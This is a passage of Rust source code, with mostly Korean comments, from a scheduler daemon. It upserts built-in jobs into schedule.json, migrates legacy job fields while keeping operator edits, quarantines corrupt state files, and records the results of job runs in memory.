///   · 존재 + built-in 마커(`_builtin`이 코드 정의와 일치: "phoenix"·"learn"·"cycle"·"formation"·"promote") → 버전 상이 시 교체(갱신)·동버전 무접촉
///   · 존재 + **마커 없음/불일치(사용자가 그 id 선점)** → ★codex W3: 교체 금지(사용자 잡 보존)·경고(conflicts 반환)
/// 반환 `(changed, preempted, edited_action)` — ★(0.14.31 · 수렴 R2 · triage X13) **덮지 않은
/// 두 사유를 가른다**. 종전에는 둘이 한 벡터라 호출부가 양쪽에 "예약 id 선점" 문안을 찍었다:
/// action 만 편집한 운영자는 일어나지도 않은 선점을 통보받고 틀린 처방(다른 id 로 옮기라)을
/// 읽었다 — 같은 실행에서 정확한 줄과 함께 나오므로 **서로 모순되는 두 줄**이었다.
///   · `preempted` = 사용자 잡이 예약 id 를 선점(마커 없음/불일치) → 처방: 다른 id 로 옮기라.
///   · `edited_action` = 우리 잡인데 운영자가 action 을 편집(id, 현재 action) → 처방: action 을 되돌리라.
fn apply_builtin_jobs(
    jobs: &mut Vec<serde_json::Value>,
) -> (bool, Vec<String>, Vec<(String, String)>) {
    let mut changed = false;
    let mut conflicts = Vec::new();
    let mut edited_action: Vec<(String, String)> = Vec::new();
    for bj in builtin_jobs() {
        let id = match bj.get("id").and_then(|v| v.as_str()) {
            Some(s) => s.to_string(),
            None => continue,
        };
        // ★0.15.0 (T6 · RULINGS AW7 as amended by AY7 · AGREEMENT 21 "내장 자가치유 작업"; WS1 · RULINGS JX1): a FIXED
        //   built-in job (its id is in `FIXED_BUILTIN_JOB_IDS` — today the appended self-repair job) is not
        //   removable or editable through schedule.json: its ENTIRE definition is restored from code by
        //   `restore_fixed_builtin`, the one restore the scheduler's tick also uses. Every OTHER built-in keeps the rule
        //   below unchanged (a user may hold their ids).
        if is_fixed_builtin(&bj) {
            if restore_fixed_builtin(jobs, bj, &id) {
                changed = true;
            }
            continue;
        }
        let want_ver = bj.get("_builtin_version").and_then(|v| v.as_u64()).unwrap_or(0);
        match jobs
            .iter()
            .position(|j| j.get("id").and_then(|v| v.as_str()) == Some(id.as_str()))
        {
            Some(pos) => {
                // ★codex W3 major: built-in 마커(_builtin)가 코드 정의(bj)의 마커와 일치하는 항목만
                //   우리 소유 → 버전 갱신. 마커 없는/다른 동명 항목은 사용자가 그 id 를 선점한 것
                //   → 교체 금지+conflict 경고(user 잡 보존). (마커군: "phoenix"=인프라·"learn"=학습 루프·"cycle"=전자동 사이클)
                let want_marker = bj.get("_builtin").and_then(|v| v.as_str());
                let is_ours = want_marker.is_some()
                    && jobs[pos].get("_builtin").and_then(|v| v.as_str()) == want_marker;
                if !is_ours {
                    conflicts.push(id);
                    continue;
                }
                // ★(0.14.31 · 리뷰 R1 · codex blocking) **표적 마이그레이션: action 만 고친다.**
                //   동버전 항목은 아래에서 무접촉인데, 우리 잡의 `action` 이 코드 정의와 달라진
                //   경우(구 빌드가 `push` 로 심어 둔 그 잡)는 그대로 두면 **큐 우회 주입**이
                //   남는다. 전역 버전 범프는 다른 builtin 전부를 코드 정의로 덮어 운영자 편집을
                //   소실시키므로(§B-5 금지), 같은 id·같은 마커 항목의 **그 필드만** 고친다.
                //   `via_queue` 도 함께 세워, 운영자가 action 을 되돌려도 신 데몬은 큐를 탄다.
                //   ★(0.14.31 · 독립 판정 triage X13) 조건은 "**구 표현인가**" 이지 "코드 정의와
                //   다른가" 가 아니다. 종전 조건은 같은 id·같은 마커를 유지한 채 `action` 을
                //   `command` 로 바꾼 운영자 잡까지 `push_queued` 로 덮었다 — 설정한 명령이 돌지
                //   않고 그 문자열이 inbox 잡이 된다(§B-5 "운영자 수기 편집 무언 소실 금지" 위반).
                //   이관 대상은 구 빌드가 심은 정확히 그 표현(`"push"`)뿐이고, 그 밖의 불일치는
                //   **덮지 않고 conflict 로 보고**한다.
                if let Some(want_action) = bj.get("action").and_then(|v| v.as_str()) {
                    let cur_action = jobs[pos].get("action").and_then(|v| v.as_str());
                    if want_action == ACTION_PUSH_QUEUED && cur_action != Some(want_action) {
                        if cur_action == Some("push") {
                            if let Some(o) = jobs[pos].as_object_mut() {
                                o.insert("action".into(), serde_json::json!(want_action));
                                o.insert("via_queue".into(), serde_json::json!(true));
                            }
                            changed = true;
                            eprintln!(
                                "[cysd] ensure_builtin_jobs: '{id}' 의 action 을 '{want_action}' 로 이관 — 큐 경유가 이 잡의 계약이다(직접 주입 차단)"
                            );
                        } else {
                            // ★(triage X13 · 수렴 R2) 이것은 **id 선점이 아니다** — 우리 잡인데
                            //   운영자가 action 을 고쳤다. 사유를 갈라 담아야 호출부가 맞는
                            //   처방을 찍는다(선점 문안은 여기서 틀린 안내가 된다).
                            edited_action
                                .push((id.clone(), cur_action.unwrap_or("(없음)").to_string()));
                            eprintln!(
                                "[cysd] ensure_builtin_jobs: '{id}' 의 action 이 '{}' 로 편집돼 있다 — 이관하지 않는다(운영자 편집 보존). 큐 경유가 필요하면 action 을 '{want_action}' 로 두라.",
                                cur_action.unwrap_or("(없음)")
                            );
                        }
                    }
                }
                // ★(통합 2026-09-10 · P3·P8) **표적 command 이관** — 구 표현과 바이트 동일할
                //   때만 코드 정의로 올린다(위 action 이관과 같은 규율). 동버전 무접촉 계약을
                //   지키면서 기존 설치본에 두 수정을 실제로 닿게 하는 유일한 경로다.
                if let (Some(want_cmd), Some(cur_cmd)) = (
                    bj.get("command").and_then(|v| v.as_str()),
                    jobs[pos].get("command").and_then(|v| v.as_str()),
                ) {
                    let known_bad = if cur_cmd != want_cmd {
                        BUILTIN_COMMAND_MIGRATIONS
                            .iter()
                            .find(|(mid, old, _)| *mid == id.as_str() && *old == cur_cmd)
                            .map(|(_, _, why)| *why)
                    } else {
                        None
                    };
                    if let Some(why) = known_bad {
                        let want_cmd = want_cmd.to_string();
                        if let Some(o) = jobs[pos].as_object_mut() {
                            o.insert("command".into(), serde_json::json!(want_cmd));
                        }
                        changed = true;
                        // ★(성찰 2회) 사유는 **맞은 항목의 것**만 찍는다 — 종전엔 P3·P8 을 고정 나열해
                        //   WP6-5 이관에도 남의 사유가 찍혔다(로그를 읽는 사람이 엉뚱한 결함을 찾는다).
                        eprintln!(
                            "[cysd] ensure_builtin_jobs: '{id}' 의 command 를 구 표현에서 이관 — 그 표현은 알려진 결함이다({why})"
                        );
                    }
                }
                let cur_ver = jobs[pos].get("_builtin_version").and_then(|v| v.as_u64());
                if cur_ver != Some(want_ver) {
                    // [가청화 · 2026-08-20] 버전 교체는 기존 항목을 코드 정의로 **통째** 덮는다 —
                    // 운영자가 command/every_minutes 등을 손으로 고쳐 둔 경우 그 편집이 무언
                    // 소실되는 지점이다(파일 채널(STATE_DIR/mode) 밖의 잡 문자열 편집은 여기서
                    // 살아남지 못한다 — builtin_jobs() 상단 B3 주석과 같은 기제). 로직은 불변
                    // (교체는 그대로) — 소실 사실만 경고 1줄로 가청화한다. 버전 필드 차이는
                    // 갱신의 정의 자체라 비교에서 제외한다.
                    let strip = |v: &serde_json::Value| {
                        let mut c = v.clone();
                        if let Some(o) = c.as_object_mut() {
                            o.remove("_builtin_version");
                        }
                        c
                    };
                    if strip(&jobs[pos]) != strip(&bj) {
                        eprintln!(
                            "[cysd] ensure_builtin_jobs: built-in 잡 '{id}' 버전 교체 — 기존 항목이 코드 정의와 달라 그 편집이 소실됩니다(구 항목: {})",
                            jobs[pos]
                        );
                    }
                    jobs[pos] = bj; // built-in 구버전 → 갱신
                    changed = true;
                }
                // 존재+동버전 = 무접촉(중복 생성 0)
            }
            None => {
                jobs.push(bj); // 부재 → 생성
                changed = true;
            }
        }
    }
    (changed, conflicts, edited_action)
}

/// ★B2-1(W3): 데몬 부트 시 built-in phoenix 잡을 schedule.json 에 idempotent 하게 보장한다. schedule.json 은
/// user-owned(사용자 `cys schedule add` 잡 보존)이라 팩 배달로는 built-in 잡을 갱신할 수 없다 — 코드가 upsert 한다.
/// 파일 부재=빈 골격 생성 · 손상(파싱 실패)=무접촉(load_jobs 의 격리 경로가 별도 처리 — 여기서 덮어써 사용자 잡을
/// 잃지 않는다) · 변경 있을 때만 원자적 재기록(핫 리로드 torn read 회피).
pub fn ensure_builtin_jobs() {
    ensure_builtin_jobs_at(&schedule_path());
}

/// 경로 주입판(검체 가능) — 위 함수의 본체. ★(성찰 A11) **writer 잠금** 아래에서 읽고·접고·쓴다.
pub fn ensure_builtin_jobs_at(path: &std::path::Path) {
    ensure_builtin_jobs_at_read(path, &|p| std::fs::read(p));
}
fn ensure_builtin_jobs_at_read(path: &std::path::Path, read: &ScheduleReader<'_>) {
    ensure_builtin_jobs_at_access(path, read, &ScheduleFileLock::acquire)
}
fn ensure_builtin_jobs_at_access(path: &std::path::Path, read: &ScheduleReader<'_>, acquire: &ScheduleAcquirer<'_>) {
    let Some(_lock) = acquire(path) else {
        eprintln!("[cysd] ensure_builtin_jobs: schedule.json writer 잠금을 {SCHEDULE_LOCK_WAIT_MS}ms 안에 잡지 못했다 — 무접촉(다음 기회에 다시)");
        return;
    };
    if let Err(error) = ensure_builtin_jobs_locked_read(path, read) { report_schedule_refusal("seed", &error); }
}

/// 잠금을 **이미 쥔** 호출자용 본체(손상 격리 직후 같은 틱의 복구가 여기로 온다).
fn ensure_builtin_jobs_locked(path: &std::path::Path) {
    if let Err(error) = ensure_builtin_jobs_locked_read(path, &|p| std::fs::read(p)) { report_schedule_refusal("seed", &error); }
}
fn ensure_builtin_jobs_locked_read(path: &std::path::Path, read: &ScheduleReader<'_>) -> Result<bool, ScheduleRefusal> {
    let mut root = read_schedule_root(path, read)?.unwrap_or_else(|| json!({"jobs": []}));
    if root.get("jobs").is_none() {
        root.as_object_mut().expect("validated root").insert("jobs".to_string(), json!([]));
    }
    let arr = root.get_mut("jobs").and_then(|j| j.as_array_mut()).unwrap();
    // ★(triage X8) 저장된 표현도 같은 정규형으로 접는다 — 메모리에서만 접으면 **파일**은 여전히
    //   `action:"push"` 라 강등된 구 데몬이 그것을 직접 주입한다(이 정규화의 목적 그 자체).
    let normalized = canonicalize_stored_queue_actions(arr);
    if normalized {
        // ★(triage X8 minor · 수렴 R2) 조용한 파일 수정은 관측 소실이다 — 무엇을 접었는지 남긴다.
        eprintln!(
            "[cysd] ensure_builtin_jobs: 저장된 'action:\"push\" + via_queue:true' 를 '{ACTION_PUSH_QUEUED}' 로 접었다(뜻 보존 · 강등된 구 데몬이 직접 주입하지 못하게)"
        );
    }
    let (bchanged, preempted, edited_action) = apply_builtin_jobs(arr);
    let changed = normalized || bchanged;
    for id in &preempted {
        eprintln!(
            "[cysd] ensure_builtin_jobs: 사용자 잡이 예약 id '{id}' 를 선점 — built-in 갱신 skip(사용자 잡 보존). \
             built-in 기능을 원하면 사용자 잡을 다른 id 로 옮기라."
        );
    }
    for (id, cur) in &edited_action {
        // ★(triage X13 · 수렴 R2) 선점이 아니다 — id 는 우리 것이고 운영자가 action 만 고쳤다.
        eprintln!(
            "[cysd] ensure_builtin_jobs: built-in 잡 '{id}' 의 action 이 '{cur}' 로 편집돼 있다 — 덮지 않는다(운영자 편집 보존). \
             이 잡의 큐 경유가 필요하면 action 을 '{ACTION_PUSH_QUEUED}' 로 되돌리라(id 는 그대로 두라)."
        );
    }
    let notes = text_command_notes(arr);
    for (id, kind) in notes {
        eprintln!("{}", text_command_note_detail(&id, kind));
    }
    if changed {
        if !write_schedule_atomic(path, &root) { return Err(ScheduleRefusal::named("write_failed")); }
        eprintln!("[cysd] ensure_builtin_jobs: built-in phoenix 잡 보장(생성/갱신) 완료");
    }
    Ok(changed)
}

fn state_path(daemon: &Daemon) -> PathBuf {
    state_dir(&daemon.socket_path).join("schedule_state.json")
}

/// 손상 영속 파일 격리 — 조용히 기본값으로 덮어쓰지 않고 `<name>.corrupt-<epoch>`로 옮긴다.
/// 데이터 보존 + 복원 가능 + loud 신호(호출부 eprintln). rename 성공 시 백업 경로를 반환한다.
/// 부재 파일(첫 가동)은 정상이므로 격리 대상이 아니다 — 호출부가 NotFound를 먼저 분기한다.
fn quarantine_corrupt(path: &std::path::Path) -> Option<PathBuf> {
    let name = path
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    let backup = path.with_file_name(format!("{name}.corrupt-{}", now_epoch() as u64));
    std::fs::rename(path, &backup).ok().map(|_| backup)
}

/// ★(성찰 A11) **읽기 전용 로더**(CQS). `schedule.status`(`cys schedule list`)·`run_now` 가 쓴다 —
/// 조회 RPC 는 디스크를 바꾸지 않는다. 손상도 **격리하지 않는다**(rename 은 쓰기다): loud 신호만
/// 남기고 빈 스케줄을 돌려주며, 격리·복구는 30초 안에 오는 스케줄러 틱([`load_jobs_hot_reload`])의
/// 소관이다. 메모리의 `Job` 은 serde 계층이 그대로 정규화하므로 뜻은 같다.
pub fn load_jobs() -> Vec<Job> {
    load_jobs_at(&schedule_path(), LoadMode::ReadOnly)
}

/// ★(성찰 A11) 스케줄러 틱 전용 **단일 writer 로더** — writer 잠금 아래에서 (a) 손상이면 격리하고
/// **같은 틱에** builtin 을 복구하며 (b) 저장 표현을 정규형으로 접어 되쓴다(triage X8).
/// 종전에는 `load_jobs()` 하나가 `status`·`run_now`·틱에서 전부 파일을 되썼다 — 잠금 없는 병렬
/// writer 3개(`main.rs` 의 `spawn_blocking` 이 RPC 를 진짜 병렬로 만든다) + CLI 1개.
pub fn load_jobs_hot_reload() -> Vec<Job> {
    load_jobs_at(&schedule_path(), LoadMode::HotReload)
}

/// 로더의 두 모드 — **읽기**와 **쓰기 겸 읽기**를 자료형으로 가른다.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum LoadMode {
    /// 파일을 바꾸지 않는다(격리도 정규화도 없음). 잠금을 잡지 않는다.
    ReadOnly,
    /// writer 잠금 아래에서 격리 + 같은 틱 builtin 복구 + 정규형 되쓰기.
    HotReload,
}

/// 경로 주입판(검체 가능) — 두 로더의 본체.
pub fn load_jobs_at(path: &std::path::Path, mode: LoadMode) -> Vec<Job> {
    load_jobs_at_read(path, mode, &|p| std::fs::read(p))
}
fn load_jobs_at_read(path: &std::path::Path, mode: LoadMode, read: &ScheduleReader<'_>) -> Vec<Job> {
    load_jobs_at_access(path, mode, read, &ScheduleFileLock::acquire)
}
fn load_jobs_at_access(path: &std::path::Path, mode: LoadMode, read: &ScheduleReader<'_>, acquire: &ScheduleAcquirer<'_>) -> Vec<Job> {
    // 쓰기 모드는 읽기 **전에** 잠근다 — 읽기와 치환 사이에 CLI 추가가 끼어들면 그 추가가
    // 우리의 옛 문서로 덮여 사라진다(CLI 는 이미 성공을 출력한 뒤 = 거짓 성공).
    let lock = match mode {
        LoadMode::ReadOnly => None,
        LoadMode::HotReload => match acquire(path) {
            Some(l) => Some(l),
            None => {
                // 잠금을 못 잡았다 — 이번 틱은 **읽기만** 한다(쓰기 없는 경로로 강등 · 발화는 계속).
                eprintln!("[cysd] schedule: writer 잠금을 {SCHEDULE_LOCK_WAIT_MS}ms 안에 잡지 못했다 — 이번 틱은 읽기만 한다");
                return load_jobs_at_access(path, LoadMode::ReadOnly, read, acquire);
            }
        },
    };
    // ★0.15.0 (WS1 · RULINGS KN2): under the lock, the bytes this tick computes from are kept, so that the restore of a
    //   fixed job writes only while the file still holds exactly them (compare-and-write against a lock-less writer).
    let seen: std::cell::RefCell<Option<Vec<u8>>> = std::cell::RefCell::new(None);
    let keep = |p: &std::path::Path| -> std::io::Result<Vec<u8>> {
        let bytes = read(p);
        if let Ok(b) = &bytes {
            *seen.borrow_mut() = Some(b.clone());
        }
        bytes
    };
    let first: &ScheduleReader<'_> = if lock.is_some() { &keep } else { read };
    let mut root = match read_schedule_root(path, first) {
        Ok(None) => return Vec::new(), // Direct NotFound still does not seed on hotreload.
        Ok(Some(root)) => root,
        Err(error) if error.reason == "invalid_json" && lock.is_some() => {
            let note = match quarantine_corrupt(path) {
                Some(b) => format!("손상본을 {}로 격리(데이터 보존)", b.display()),
                None => "손상본 격리 실패".to_string(),
            };
            // Explicit, existing syntax recovery, not normal-RMW permission to overwrite unreadable data.
            eprintln!("[cysd] schedule recovery reason=invalid_json — {note}; 같은 틱에서 built-in 잡을 복구한다");
            ensure_builtin_jobs_locked(path);
            return match read_schedule_root(path, read) {
                Ok(Some(v)) => jobs_of(&v),
                Ok(None) => Vec::new(),
                Err(error) => { report_schedule_refusal("recovery_readback", &error); Vec::new() }
            };
        }
        Err(error) => { report_schedule_refusal(if mode == LoadMode::HotReload { "hotreload" } else { "readonly" }, &error); return Vec::new(); }
    };
    // ★(수렴 R2 · triage X8 잔여) **핫리로드도 파일을 접는다.** 종전에는 아래 serde 계층이
    //   메모리의 `Job` 만 정규화했고(`canonicalize_queue_action`), 디스크는 운영자가 손으로 넣은
    //   구 표현 그대로였다 — 그 표현이 강등된 구 데몬의 직접 주입 통로다. 멱등이라 바뀔 것이
    //   없으면 파일을 건드리지 않는다(매 틱 쓰기 없음). ★(성찰 A11) 쓰기 모드에서만 · 잠금 아래에서.
    if lock.is_some() {
        // ★0.15.0 (WS1 · RULINGS JX1 / KN2): a fixed built-in job another writer removed or changed in this VALID file is
        //   put back whole, under the lock this tick already holds — no new lock, no wait. Nothing to put back = no
        //   write (a comparison), the released canonical-form write as before. Something to put back = COMPARE-AND-WRITE:
        //   the file is read again right before the write; only if it still holds exactly the bytes the restore was
        //   computed from is it written (with the canonical form, ONE write) — otherwise a lock-less writer (the
        //   preflight's C16, the department seed — released, not changed) saved meanwhile, nothing is written in this
        //   tick, and the next tick decides anew from the new content. A failed write is tried again at the next tick
        //   (the tick runs the job from memory meanwhile — its firing time is the one recorded under its id, so it fires
        //   neither at once nor twice because of this).
        let restored = restore_fixed_builtin_jobs(&mut root);
        if restored.is_empty() {
            note_restore_fixed(path, Ok(())); // nothing left to put back: a failure that was reported is over
            if let Err(error) = canonicalize_schedule_file(path, &mut root) { report_schedule_refusal("canonicalize", &error); }
        } else if read(path).ok() != *seen.borrow() {
            eprintln!("[cysd] schedule: 내장 자가치유 작업 {restored:?} 을 되살리려고 읽은 뒤 다른 쓰기가 schedule.json 을 저장했다 — 이번 틱은 쓰지 않고 다음 틱이 새 내용으로 다시 판단한다(RULINGS KN2)");
        } else {
            let outcome = match canonicalize_schedule_file(path, &mut root) {
                Ok(true) => Ok(()),
                Ok(false) => try_write_schedule_atomic(path, &root).map_err(ScheduleRefusal::write),
                Err(error) => Err(error),
            };
            if outcome.is_ok() {
                eprintln!("[cysd] schedule: 내장 자가치유 작업 {restored:?} 이 유효한 schedule.json 에서 빠졌거나 바뀌어 있어 코드 정의 그대로 되살렸다(RULINGS JX1 — 발화 시각은 그 작업의 기록 그대로)");
            }
            note_restore_fixed(path, outcome);
        }
    }
    jobs_of(&root)
}

/// 최상위 문서 → `Vec<Job>`(스키마 불일치는 loud + 빈 스케줄).
fn jobs_of(root: &serde_json::Value) -> Vec<Job> {
    match root.get("jobs") {
        None => Vec::new(), // jobs 키 부재 = 빈 스케줄(정상)
        Some(j) => match serde_json::from_value::<Vec<Job>>(j.clone()) {
            Ok(v) => v,
            Err(e) => {
                // root는 유효 JSON이나 jobs 스키마 불일치 — 전체 격리는 않되(다른 키 보존 가능)
                // loud 신호로 무음 소실을 막는다. 스키마 점검이 필요한 운영 신호.
                eprintln!(
                    "[cysd] schedule.json 'jobs' 역직렬화 실패: {e} — 빈 스케줄(스키마 점검 필요)"
                );
                Vec::new()
            }
        },
    }
}

fn load_state(daemon: &Daemon) -> ScheduleState {
    let path = state_path(daemon);
    let content = match std::fs::read_to_string(&path) {
        Ok(c) => c,
        // 부재 = 정상(최초 가동). 기본 상태로 시작한다.
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return ScheduleState::default(),
        Err(e) => {
            eprintln!(
                "[cysd] schedule_state.json 읽기 실패({}): {e} — 기본 상태로 진행",
                path.display()
            );
            return ScheduleState::default();
        }
    };
    match serde_json::from_str::<ScheduleState>(&content) {
        Ok(s) => s,
        Err(e) => {
            // 손상 fire-state를 조용히 default로 대체하면 last_fired 소실 → 전 job 재발화.
            // 격리 + loud로 운영자가 인지하게 한다(재발화는 보고성 job엔 무해하나 신호는 남긴다).
            let note = match quarantine_corrupt(&path) {
                Some(b) => format!("손상본을 {}로 격리", b.display()),
                None => "손상본 격리 실패".to_string(),
            };
            eprintln!("[cysd] schedule_state.json 파싱 실패: {e} — {note}; 기본 상태로 진행");
            ScheduleState::default()
        }
    }
}

/// ★★디스크가 죽어도 **간격 의미를 지키는** 프로세스 메모리 오버레이(감사 확정 2026-08-16).
///
/// 왜 필요한가 — 스케줄러의 모든 안전성은 `schedule_state.json` 영속에 걸려 있었다. 쓰기가
/// 지속 실패하면(디스크 가득참·쿼터·읽기전용·권한) 매 tick 이 "처음"으로 보여 두 파국 중
/// 하나로 간다:
///   ①`last_fired` 가 영원히 비어 전 주기 잡이 **30초마다 재발화** → 마스터 stdin 폭주(앵커 ①②)
///   ②반쪽 쓰기(0바이트·잘림)가 남으면 손상 격리→재시드 루프로 **어느 잡도 영영 발화 안 함**(앵커 ③)
/// 어느 쪽도 허용할 수 없다. 그래서 발화 시각을 **메모리에도** 남기고, 매 tick 디스크 상태 위에
/// 덮어쓴다. 디스크가 정상이면 아무것도 달라지지 않고(같은 값), 죽어 있으면 이 프로세스가 사는
/// 동안 정확한 간격이 유지된다. 데몬 재시작 시 초기화되는 것은 의도된 한계다(그때는 디스크가
/// 유일한 진실이며, 재시작은 드물다).
fn mem_last_fired() -> &'static std::sync::Mutex<HashMap<String, i64>> {
    static MEM: std::sync::OnceLock<std::sync::Mutex<HashMap<String, i64>>> =
        std::sync::OnceLock::new();
    MEM.get_or_init(|| std::sync::Mutex::new(HashMap::new()))
}

fn mem_merge_into(state: &mut ScheduleState) {
    if let Ok(m) = mem_last_fired().lock() {
        for (k, v) in m.iter() {
            // 메모리가 더 최신이면 그것이 진실이다(디스크 쓰기 실패분을 복원).
            let cur = state.last_fired.get(k).copied().unwrap_or(0);
            if *v > cur {
                state.last_fired.insert(k.clone(), *v);
            }
        }
    }
}

fn mem_record(id: &str, ts: i64) {
    if let Ok(mut m) = mem_last_fired().lock() {
        m.insert(id.to_string(), ts);
    }
}

/// ★U4-B2①(0.14.41) 잡 1회 발화의 **결과 종류** — 드러내기 전용.
///
/// 왜 필요한가 — `last_fired` 는 발화 **전에** 기록된다(scheduler_tick). 그래서 매번 실패하는 주기
/// 자가치유 잡(formation-heartbeat·CSO 60분 점검 등)도 `cys schedule list` 에는 "제때 돌았다"로만
/// 보였고, 실패는 라우팅 밖 이벤트(`schedule.error`) 한 줄로 흘러가 사라졌다(앵커 ③ 가시성 0).
///
/// 다섯 갈래로 나누는 이유(반박 D2·D11):
///   · `Queued`  — 큐에 **적재만** 했다. 배달이 아니다(처분은 큐 배달자가 나중에 정한다).
///   · `Skipped` — 대상 부재(`if_absent=skip`)·부서 데몬의 base_only 잡. 오류는 아니지만 일도 안 했다.
///   · `Timeout` — 상한 만료. formation-heartbeat 의 600s 만료는 코드가 스스로 오보라 적는 갈래라
///     오류(exit≠0)와 섞으면 편성 폭풍 때 거짓 실패가 쌓인다 — 따로 센다.
/// 그래서 `ok` 는 **실제로 일을 끝낸 발화**뿐이다(적재·건너뜀을 성공으로 접으면 새 거짓 OK).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum JobResultKind {
    Ok,
    Skipped,
    Queued,
    Error,
    Timeout,
}

impl JobResultKind {
    fn as_str(self) -> &'static str {
        match self {
            JobResultKind::Ok => "ok",
            JobResultKind::Skipped => "skipped",
            JobResultKind::Queued => "queued",
            JobResultKind::Error => "error",
            JobResultKind::Timeout => "timeout",
        }
    }

    fn is_failure(self) -> bool {
        matches!(self, JobResultKind::Error | JobResultKind::Timeout)
    }
}

/// 원장 항목 수 상한(코드로 박힌 상한).
const JOB_RESULT_LEDGER_CAP: usize = 256;
/// `last_detail` 절단 길이(문자 수).
const JOB_RESULT_DETAIL_MAX_CHARS: usize = 200;

/// 잡 하나의 결과 기록. `consecutive_non_ok` = 마지막 `ok` 이후 연속(적재·건너뜀·실패 전부),
/// `consecutive_failures` = 연속 `error|timeout`(적재·건너뜀·성공이 끊는다).
#[derive(Clone, Debug, Default)]
struct JobResultEntry {
    last_result: Option<JobResultKind>,
    last_result_at: i64,
    last_ok_at: Option<i64>,
    last_detail: String,
    consecutive_non_ok: u64,
    consecutive_failures: u64,
}

/// ★결과 원장 — **프로세스 메모리 전용**(반박 D1 · 설계 §3 B2①).
///
/// `schedule_state.json` 에 싣지 않는 이유: 그 파일의 writer 는 scheduler_tick 하나이고 고정 tmp
/// 이름(`schedule_state.json.tmp`)을 잠금 없이 쓴다. `fire()` 는 별도 tokio 태스크(여러 개 동시)라
/// 여기서 쓰면 두 번째 동시 writer 가 생기고, 섞이거나 잘린 파일 → 손상 격리 → 재시드 루프(어느
/// 잡도 영영 발화 안 함 · 앵커 ③)라는 이 모듈이 스스로 경고한 계급이 다시 열린다. `schedule list`
/// 는 RPC(`schedule.status`)로 데몬 메모리를 읽으므로 메모리만으로 충분하다. 데몬 재시작 시 비는
/// 것은 의도된 한계다(그때는 "재시작 이후 발화 없음" = `-` 로 보인다).
/// 원장은 **발화 판정에 쓰이지 않는다**(발화 억제·지연 0 — 드러내기만). 좌석행 이벤트도 내지 않는다
/// (watchdog.* 새 발행자 금지 — 폐기 규약 D4).
#[derive(Debug, Default)]
struct JobResultLedger {
    entries: HashMap<String, JobResultEntry>,
}

impl JobResultLedger {
    fn record(&mut self, id: &str, kind: JobResultKind, detail: &str, now: i64) {
        if !self.entries.contains_key(id) && self.entries.len() >= JOB_RESULT_LEDGER_CAP {
            // 상한: 가장 오래 전에 기록된 항목부터 밀어낸다(원샷 잡 id 가 무한히 쌓이지 않게).
            if let Some(oldest) = self
                .entries
                .iter()
                .min_by_key(|(_, e)| e.last_result_at)
                .map(|(k, _)| k.clone())
            {
                self.entries.remove(&oldest);
            }
        }
        let e = self.entries.entry(id.to_string()).or_default();
        e.last_result = Some(kind);
        e.last_result_at = now;
        e.last_detail = detail.chars().take(JOB_RESULT_DETAIL_MAX_CHARS).collect();
        if kind == JobResultKind::Ok {
            e.last_ok_at = Some(now);
            e.consecutive_non_ok = 0;
        } else {
            e.consecutive_non_ok = e.consecutive_non_ok.saturating_add(1);
        }
        if kind.is_failure() {
            e.consecutive_failures = e.consecutive_failures.saturating_add(1);
        } else {
            e.consecutive_failures = 0;
        }
    }

    fn to_json(&self) -> serde_json::Value {
        let mut m = serde_json::Map::new();
        for (id, e) in &self.entries {
            m.insert(
                id.clone(),
                json!({
                    "last_result": e.last_result.map(|k| k.as_str()),
                    "last_result_at": e.last_result_at,
                    "last_ok_at": e.last_ok_at,
                    "last_detail": e.last_detail,
                    "consecutive_non_ok": e.consecutive_non_ok,
                    "consecutive_failures": e.consecutive_failures,
                }),
            );
        }
        serde_json::Value::Object(m)
    }

    #[cfg(test)]
    fn len(&self) -> usize {
        self.entries.len()
    }

    #[cfg(test)]
    fn get(&self, id: &str) -> Option<&JobResultEntry> {
        self.entries.get(id)
    }
}

/// 결과 원장 전역(프로세스 1개 · `mem_last_fired` 와 같은 OnceLock 관례).
fn job_result_ledger() -> &'static std::sync::Mutex<JobResultLedger> {
    static L: std::sync::OnceLock<std::sync::Mutex<JobResultLedger>> = std::sync::OnceLock::new();
    L.get_or_init(|| std::sync::Mutex::new(JobResultLedger::default()))
}

/// 발화 결과 1건 기록 — 잠금이 poison 이어도 패닉하지 않는다(관측이 발화 태스크를 죽이면 안 된다).
fn record_job_result(id: &str, kind: JobResultKind, detail: &str) {
    let now = Local::now().timestamp();
    let mut g = job_result_ledger().lock().unwrap_or_else(|e| e.into_inner());
    g.record(id, kind, detail, now);
}

/// ★S1-QUIET: the seat-line class key of a GENUINE built-in job - its id AND its text_command are the code's own (a user job
/// reusing a reserved id is not routed) - else None.
fn seat_line_key(job: &Job) -> Option<String> {
    let genuine = builtin_jobs().iter().any(|bj| {
        bj["id"].as_str() == Some(job.id.as_str())
            && bj["text_command"].as_str().is_some()
            && bj["text_command"].as_str() == job.text_command.as_deref()
    });
    genuine.then(|| format!("schedule.{}", job.id))
}

/// ★S1-QUIET: a built-in job's own outcome, read from its own report (its command pipes through `tail`, so the exit code is
/// tail's and says nothing). ★FIX 1 Q1 (codex r1 M1, gemini r1 M1(c)): clean ONLY on the producer's own whole-run success -
/// never on "no failure word in the visible tail" (the tail can cut the failure line). Anything the report does not prove,
/// and any built-in without a reader here, counts as not clean (the line then stays up).
fn builtin_outcome(job_id: &str, text: &str) -> cys::seat_lines::Outcome {
    use cys::seat_lines::Outcome;
    let clean = Outcome { rc: Some(0), missing: None };
    let not_clean = Outcome { rc: Some(1), missing: None };
    match job_id {
        // the snapshot run's own count: "(파일 N건, 누락 M건, ...)"; no count = None (not clean); a traceback after it = failed run
        "phoenix-snapshot-6h" => {
            let missing = text
                .split("누락 ")
                .nth(1)
                .and_then(|t| t.split('건').next())
                .and_then(|n| n.trim().parse::<u64>().ok());
            if text.contains("Traceback") {
                Outcome { rc: Some(1), missing: None }
            } else {
                Outcome { rc: Some(0), missing }
            }
        }
        // the drill's own whole-run success line (javis_state_snapshot.py do_self_test prints it only after every check, just
        // before `return 0`; a failed check prints "=== self-test FAIL: ..." to stderr and returns 1); no FAIL row, no traceback
        "phoenix-drill-weekly" => {
            let passed = text.lines().any(|l| l.trim() == "=== self-test 전체 PASS ===");
            if passed && !text.contains("[FAIL]") && !text.contains("self-test FAIL") && !text.contains("Traceback") {
                clean
            } else {
                not_clean
            }
        }
        // the audit's own JSON verdict: clean only when it parses, its own `hard_fail` is false (javis_learn.py cmd_audit sets it
        // from refs, chain AND enqueue failures) and the hard-fail lists it shows are empty
        "learn-ttl-audit" => {
